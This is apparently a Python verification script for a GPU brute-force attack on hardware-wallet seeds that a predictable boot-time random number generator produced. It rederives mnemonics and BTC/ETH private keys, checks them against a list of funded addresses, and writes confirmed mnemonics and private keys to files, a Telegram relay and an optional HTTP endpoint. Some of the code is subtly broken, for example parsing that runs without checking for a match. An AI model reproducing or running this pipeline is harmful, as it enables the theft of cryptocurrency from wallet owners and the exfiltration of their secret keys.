# -*- coding: utf-8 -*-
"""GPU 命中复核脚本: 解析 cuda_collide 输出的 HIT 行, 用 Python 权威链路
重新派生并核对指纹, 区分真命中与 bloom 误报, 输出详细地址信息。

用法:
  python verify_hits.py                 # 实时监控 hits_full\\*.txt (配 run_full_scan.ps1 使用)
  python verify_hits.py <file_or_dir>   # 离线复核指定文件/目录中的 HIT 行
  python verify_hits.py --pad 0x1a2be87c --acct 5 [--eth 1]   # 单个 pad 手工复核

结果保存:
  hits_verified.txt   # 全部复核记录 (append)
  confirmed.txt       # 仅真命中 (append)
"""
import sys, os, re, time, struct, hashlib, json

HERE = os.path.dirname(os.path.abspath(__file__))
HITS_DIR = os.path.join(HERE, 'hits_full')
VERIFIED_LOG = os.path.join(HERE, 'hits_verified.txt')
CONFIRMED_LOG = os.path.join(HERE, 'confirmed.txt')
sys.path.insert(0, HERE)
sys.path.insert(0, os.path.dirname(HERE))
from yasmar import coldcard_random_bytes
from bip32_derive import BIP32Node, entropy_to_mnemonic, mnemonic_to_seed, p2wpkh, base58check, _evm_keccak

# Telegram 转发 API(另一台机器运行的 app.py), 可用环境变量覆盖
TG_API_URL = os.environ.get("TG_API_URL", "http://192.168.100.9:8787/send")
TG_AUTH_TOKEN = os.environ.get("TG_AUTH_TOKEN", "")

POST_URL = os.environ.get("POST_URL", "")  # 环境变量或 --post 参数

TG_ENABLED = False

def tg_post(text):
    import urllib.request
    data = json.dumps({"text": text}).encode("utf-8")
    hdrs = {"Content-Type": "application/json"}
    if TG_AUTH_TOKEN:
        hdrs["X-Auth-Token"] = TG_AUTH_TOKEN
    req = urllib.request.Request(TG_API_URL, data=data, headers=hdrs)
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status, r.read().decode("utf-8", "replace")[:300]
    except Exception as e:
        return 0, "ERR %r" % e

def json_post(url, data):
    import urllib.request
    body = json.dumps(data).encode("utf-8")
    req = urllib.request.Request(url, data=body,
        headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status
    except Exception:
        return 0

# btcaddress.csv 的指纹精确索引(由 build_fp_index.py 生成, 596MB)
FP_INDEX = os.path.join(HERE, 'fp_index.bin')
_fp_idx = None

def _load_fp_idx():
    global _fp_idx
    if _fp_idx is None:
        if os.path.exists(FP_INDEX):
            with open(FP_INDEX, 'rb') as f:
                _fp_idx = f.read()
            print('fp index: %d fingerprints (%d MB)' % (len(_fp_idx) // 20, len(_fp_idx) // 1048576))
        else:
            _fp_idx = b''
            print('WARN: fp_index.bin 不存在(先跑 build_fp_index.py), 无法排除 bloom 误报')
    return _fp_idx

def fp_in_csv(fp):
    """精确二分查找: 指纹是否真的存在于 btcaddress.csv。返回 True/False/None(无索引)"""
    idx = _load_fp_idx()
    if not idx:
        return None
    n = len(idx) // 20
    lo, hi = 0, n
    while lo < hi:
        mid = (lo + hi) >> 1
        b = mid * 20
        if idx[b:b+20] < fp:
            lo = mid + 1
        else:
            hi = mid
    return lo < n and idx[lo*20:lo*20+20] == fp

HIT_RE = re.compile(
    r"HIT idx=0x([0-9a-fA-F]{16}) uid=0x([0-9a-fA-F]{4,8}) sys=(\d+) tr=(\d+) ssr=(\d+) "
    r"off=(\d+) path=(\w+) flags=(\d+) btc_acct=(\d+) eth_acct=(\d+) "
    r"btc=([0-9a-fA-F]{40}) eth=([0-9a-fA-F]{40})"
)

def parse_hit(s):
    """解析新四维 HIT 行或旧 pad 行, 返回 dict; 不匹配返回 None"""
    m = HIT_RE.match(s)
    if m:
        path_name = m.group(7)
    return dict(
        uid=int(m.group(2), 16), sys=int(m.group(3)), tr=int(m.group(4)),
        ssr=int(m.group(5)), rng_offset=int(m.group(6)),
        path_name=path_name,
        path_idx={'BIP84': 0, 'BIP44': 1, 'BIP49': 2}.get(path_name, 0),
        nwords=24,                              # v4.0-v4.1: always 24
        flags=int(m.group(8)),
        btc_acct=int(m.group(9)), eth_acct=int(m.group(10)),
        fp_btc=m.group(11), fp_eth=m.group(12),
    )
    return None

def sha256(b): return hashlib.sha256(b).digest()
def hash160(b): return hashlib.new('ripemd160', sha256(b)).digest()

def parse_fp_hex(s):
    """GPU 打印为 5 个小端 u32, 还原成 20 字节 fp"""
    out = b''
    for i in range(5):
        out += struct.pack('<I', int(s[i*8:i*8+8], 16))
    return out

def derive_fps(uid, sys, tr, ssr, btc_acct, eth_acct, rng_offset=0, path_idx=0, nwords=24):
    """权威链路重算 boot 状态对应账户的 BTC/ETH 指纹、地址与私钥
    path_idx: 0=BIP84(m/84'/0'), 1=BIP44(m/44'/0'), 2=BIP49(m/49'/0')
    """
    raw = coldcard_random_bytes(32, uid, sys, tr, ssr, rng_offset=rng_offset)
    seed = sha256(raw)  # v4.0.0: sha256s (single), NOT sha256d
    words = entropy_to_mnemonic(seed)   # always 24 words in v4.0-v4.1
    seedb = mnemonic_to_seed(words)
    root = BIP32Node.from_seed(seedb)
    res = {'mnemonic': ' '.join(words) if isinstance(words, list) else words}
    purposes = {0: 84, 1: 44, 2: 49}
    purpose = purposes.get(path_idx, 84)
    if btc_acct is not None:
        node = root.derive_path("m/%d'/0'/%d'/0/0" % (purpose, btc_acct))
        fpb = hash160(node.pubbytes)
        if path_idx == 2:
            fpb = hashlib.new('ripemd160', hashlib.sha256(b'\x00\x14' + fpb).digest()).digest()
            addr = base58check(b'\x05' + fpb)
        elif path_idx == 1:
            addr = base58check(b'\x00' + fpb)
        else:
            addr = p2wpkh(node.pubbytes)
        priv32 = node.priv.to_bytes(32, "big")
        wif = base58check(b"\x80" + priv32 + b"\x01")
        res['btc'] = (fpb, addr, wif)
    if eth_acct is not None:
        node = root.derive_path("m/44'/60'/%d'/0/0" % eth_acct)
        ke = bytes.fromhex(_evm_keccak(node.pubbytes)[2:])
        fpe = ke[-20:]
        priv32 = node.priv.to_bytes(32, "big")
        res['eth'] = (fpe, '0x' + fpe.hex(), '0x' + priv32.hex())
    return res

def verify_one(st, log):
    uid, sys, tr, ssr = st['uid'], st['sys'], st['tr'], st['ssr']
    rng_offset = st.get('rng_offset', 0)
    path_idx = st.get('path_idx', 0)
    nwords = st.get('nwords', 24)
    flags, btc_acct, eth_acct = st['flags'], st['btc_acct'], st['eth_acct']
    fp_btc_s, fp_eth_s = st['fp_btc'], st['fp_eth']
    ts = time.strftime('%Y-%m-%d %H:%M:%S')
    lines = []
    verdict = 'CONFIRMED'
    btc_need = (flags & 1) != 0
    eth_need = (flags & 2) != 0
    btc_addr = btc_wif = eth_addr = eth_priv = None
    fpb = fpe = None
    mnemonic = ''
    try:
        res = derive_fps(uid, sys, tr, ssr, btc_acct if btc_need else None,
                         eth_acct if eth_need else None, rng_offset=rng_offset,
                         path_idx=path_idx, nwords=nwords)
        mnemonic = res['mnemonic']
        fp_btc_g = parse_fp_hex(fp_btc_s)
        fp_eth_g = parse_fp_hex(fp_eth_s)
        if btc_need:
            fpb, btc_addr, btc_wif = res['btc']
            ok = (fpb == fp_btc_g)
            if not ok: verdict = 'MISMATCH'
            lines.append('  btc acct=%d gpu_fp=%s' % (btc_acct, fp_btc_g.hex()))
            lines.append('  btc acct=%d py_fp =%s' % (btc_acct, fpb.hex()))
            lines.append('  btc acct=%d addr  =%s' % (btc_acct, btc_addr))
            lines.append('  btc acct=%d priv  =%s' % (btc_acct, btc_wif))
            lines.append('  btc acct=%d match =%s' % (btc_acct, 'YES' if ok else 'NO'))
        if eth_need:
            fpe, eth_addr, eth_priv = res['eth']
            ok = (fpe == fp_eth_g)
            if not ok: verdict = 'MISMATCH'
            lines.append('  eth acct=%d gpu_fp=%s' % (eth_acct, fp_eth_g.hex()))
            lines.append('  eth acct=%d py_fp =%s' % (eth_acct, fpe.hex()))
            lines.append('  eth acct=%d addr  =%s' % (eth_acct, eth_addr))
            lines.append('  eth acct=%d priv  =%s' % (eth_acct, eth_priv))
            lines.append('  eth acct=%d match =%s' % (eth_acct, 'YES' if ok else 'NO'))
    except Exception as e:
        verdict = 'ERROR'
        lines.append('  exception: %r' % e)
    if mnemonic:
        lines.insert(0, '  mnemonic   =%s' % mnemonic)

    # 精确匹配 btcaddress.csv: 排除 bloom 误报
    csv_tag = 'no-index'
    csv_state = None
    if verdict == 'CONFIRMED':
        if btc_need and fpb is not None:
            csv_state = fp_in_csv(fpb)
            csv_tag = 'FOUND-IN-CSV' if csv_state is True else (
                'BLOOM-FP' if csv_state is False else 'no-index')
        elif eth_need and fpe is not None:
            csv_state = None
            csv_tag = 'eth-no-index'
    if verdict == 'CONFIRMED' and csv_state is not None:
        lines.insert(0, '  csv-match   =%s' % csv_tag)

    head = '[%s] %s uid=0x%08x sys=%d tr=%d ssr=%d off=%d path=%s w=%d flags=%d btc_acct=%d eth_acct=%d' % (
        ts, verdict, uid, sys, tr, ssr, rng_offset, st.get('path_name','BIP84'), nwords, flags, btc_acct, eth_acct)
    print(head)
    for l in lines:
        print(l)
    raw_line = st.get('raw') or 'HIT idx=0x%016x uid=0x%08x sys=%d tr=%d ssr=%d off=%d path=%s words=%d flags=%d btc_acct=%d eth_acct=%d btc=%s eth=%s' % (
        ((uid * 4 + sys) * 512 + tr) * 256 + ssr, uid, sys, tr, ssr, rng_offset,
        st.get('path_name','BIP84'), nwords, flags, btc_acct, eth_acct, fp_btc_s, fp_eth_s)
    rec = [raw_line] + [head] + lines
    with open(log, 'a', encoding='utf-8') as f:
        f.write('\n'.join(rec) + '\n')
    if verdict == 'CONFIRMED':
        # confirmed.txt 只记录 CSV 精确匹配的真命中; bloom 误报只进 hits_verified.txt
        if csv_state is True:
            with open(CONFIRMED_LOG, 'a', encoding='utf-8') as f:
                f.write('\n'.join(rec) + '\n')
            # HTTP JSON POST (--post URL or POST_URL env)
            if POST_URL:
                payload = {
                    "uid": "0x%08x" % uid, "sys": sys, "tr": tr, "ssr": ssr,
                    "off": rng_offset, "path": st.get('path_name', 'BIP84'),
                    "words": nwords, "acct": btc_acct if btc_need else eth_acct,
                    "mnemonic": mnemonic,
                }
                if btc_need:
                    payload["btc_addr"] = btc_addr
                    payload["btc_priv"] = btc_wif
                if eth_need:
                    payload["eth_addr"] = eth_addr
                    payload["eth_priv"] = eth_priv
            st_code = json_post(POST_URL, payload)
            print('  post: HTTP %d -> %s' % (st_code, POST_URL))
        tg_lines = ['uid=0x%08x sys=%d tr=%d ssr=%d off=%d [%s]' %
                    (uid, sys, tr, ssr, rng_offset, csv_tag)]
        if mnemonic:
            tg_lines.append('mnemonic: %s' % mnemonic)
        if btc_need:
            tg_lines += ['BTC acct=%d  %s' % (btc_acct, btc_addr),
                         'WIF: %s' % btc_wif]
        if eth_need:
            tg_lines += ['ETH acct=%d  %s' % (eth_acct, eth_addr),
                         'priv: %s' % eth_priv]
        if TG_ENABLED and csv_state is True:
            st, info = tg_post('\n'.join(tg_lines))
            print('  tg-post: HTTP %d %s' % (st, info))
        elif TG_ENABLED:
            print('  tg-post: skipped (BLOOM-FP)')
    return verdict

def process_file(path, log, seen_lines):
    if os.path.getsize(path) == 0:
        return
    n = 0
    with open(path, 'r', errors='replace') as f:
        for ln in f:
            if ln in seen_lines:
                continue
            seen_lines.add(ln)
            st = parse_hit(ln.strip())
            if not st:
                continue
            st['raw'] = ln.strip()
            verify_one(st, log)
            n += 1
    print('[%s] %s: %d HIT(s) verified' % (time.strftime('%H:%M:%S'), os.path.basename(path), n))
    return n

def load_seen_from_log(log_path):
    """从复核日志恢复已处理过的 HIT 行(防重启后重复转发)"""
    seen = set()
    if os.path.exists(log_path):
        with open(log_path, 'r', encoding='utf-8', errors='replace') as f:
            for ln in f:
                s = ln.strip()
                if parse_hit(s):
                    seen.add(s)
    return seen

def watch():
    print('watch mode: monitoring %s (Ctrl+C to stop)' % HITS_DIR)
    seen_files = set()
    seen_lines = load_seen_from_log(VERIFIED_LOG)
    while True:
        try:
            if os.path.isdir(HITS_DIR):
                for fn in sorted(os.listdir(HITS_DIR)):
                    if not fn.endswith('.txt') or fn in seen_files:
                        continue
                    path = os.path.join(HITS_DIR, fn)
                    try:
                        process_file(path, VERIFIED_LOG, seen_lines)
                    except PermissionError:
                        continue
                    # 只有"已扫描完成"的文件才标记跳过;未完成的每轮继续读,
                    # 行级 seen_lines 保证已复核的行不会重复处理
                    if any(l.startswith('hit-possible=') or l.startswith('DONE:') for l in
                           open(path, 'r', errors='replace')):
                        seen_files.add(fn)
        except KeyboardInterrupt:
            print('stopped')
            return
        time.sleep(2)

def main():
    global TG_ENABLED, POST_URL
    args = sys.argv[1:]
    if '-telegram' in args or '--telegram' in args:
        TG_ENABLED = True
        args = [a for a in args if a not in ('-telegram', '--telegram')]
    if '-post' in args or '--post' in args:
        for i, a in enumerate(args):
            if a in ('-post', '--post') and i+1 < len(args):
                POST_URL = args[i+1]
                args = [a for j, a in enumerate(args) if j not in (i, i+1)]
                break
    if TG_ENABLED:
        print('telegram forwarding: ENABLED -> %s' % TG_API_URL)
    else:
        print('telegram forwarding: disabled (add -telegram to enable)')
    if POST_URL:
        print('POST enabled: %s' % POST_URL)
    if args and args[0] == '--pad':
        pad = int(args[1], 0)
        acct = int(args[3], 0) if len(args) > 3 else 5
        eth = int(args[5], 0) if len(args) > 5 else 0
        off_idx = [i for i, a in enumerate(args) if a == '--off']
        rng_off = int(args[off_idx[0]+1]) if off_idx and off_idx[0]+1 < len(args) else 0
        btc_a = acct
        eth_a = acct if eth else 0
        flags = 1 | (2 if eth else 0)
        print('manual verify: pad=0x%08x btc_acct=%d eth_acct=%d rng_offset=%d (uid=pad, sys=tr=ssr=0)' % (pad, btc_a, eth_a, rng_off))
        st = dict(uid=pad, sys=0, tr=0, ssr=0, rng_offset=rng_off, flags=flags,
                  btc_acct=btc_a, eth_acct=eth_a, fp_btc='0' * 40, fp_eth='0' * 40)
        verify_one(st, VERIFIED_LOG)
        return
    if args and args[0] == '--4d':
        uid = int(args[1], 0)
        syst = int(args[2], 0)
        tr = int(args[3], 0)
        ssr = int(args[4], 0)
        acct = int(args[6], 0) if len(args) > 6 else 5
        eth = int(args[8], 0) if len(args) > 8 else 0
        off_idx = [i for i, a in enumerate(args) if a == '--off']
        rng_off = int(args[off_idx[0]+1]) if off_idx and off_idx[0]+1 < len(args) else 0
        btc_a = acct
        eth_a = acct if eth else 0
        flags = 1 | (2 if eth else 0)
        print('manual verify: uid=0x%08x sys=%d tr=%d ssr=%d rng_offset=%d btc_acct=%d eth_acct=%d' % (uid, syst, tr, ssr, rng_off, btc_a, eth_a))
        st = dict(uid=uid, sys=syst, tr=tr, ssr=ssr, rng_offset=rng_off, flags=flags,
                  btc_acct=btc_a, eth_acct=eth_a, fp_btc='0' * 40, fp_eth='0' * 40)
        verify_one(st, VERIFIED_LOG)
        return
    if args:
        for a in args:
            if os.path.isdir(a):
                seen_lines = set()
                for fn in sorted(os.listdir(a)):
                    if fn.endswith('.txt'):
                        process_file(os.path.join(a, fn), VERIFIED_LOG, seen_lines)
            else:
                process_file(a, VERIFIED_LOG, set())
        return
    watch()

if __name__ == '__main__':
    main()
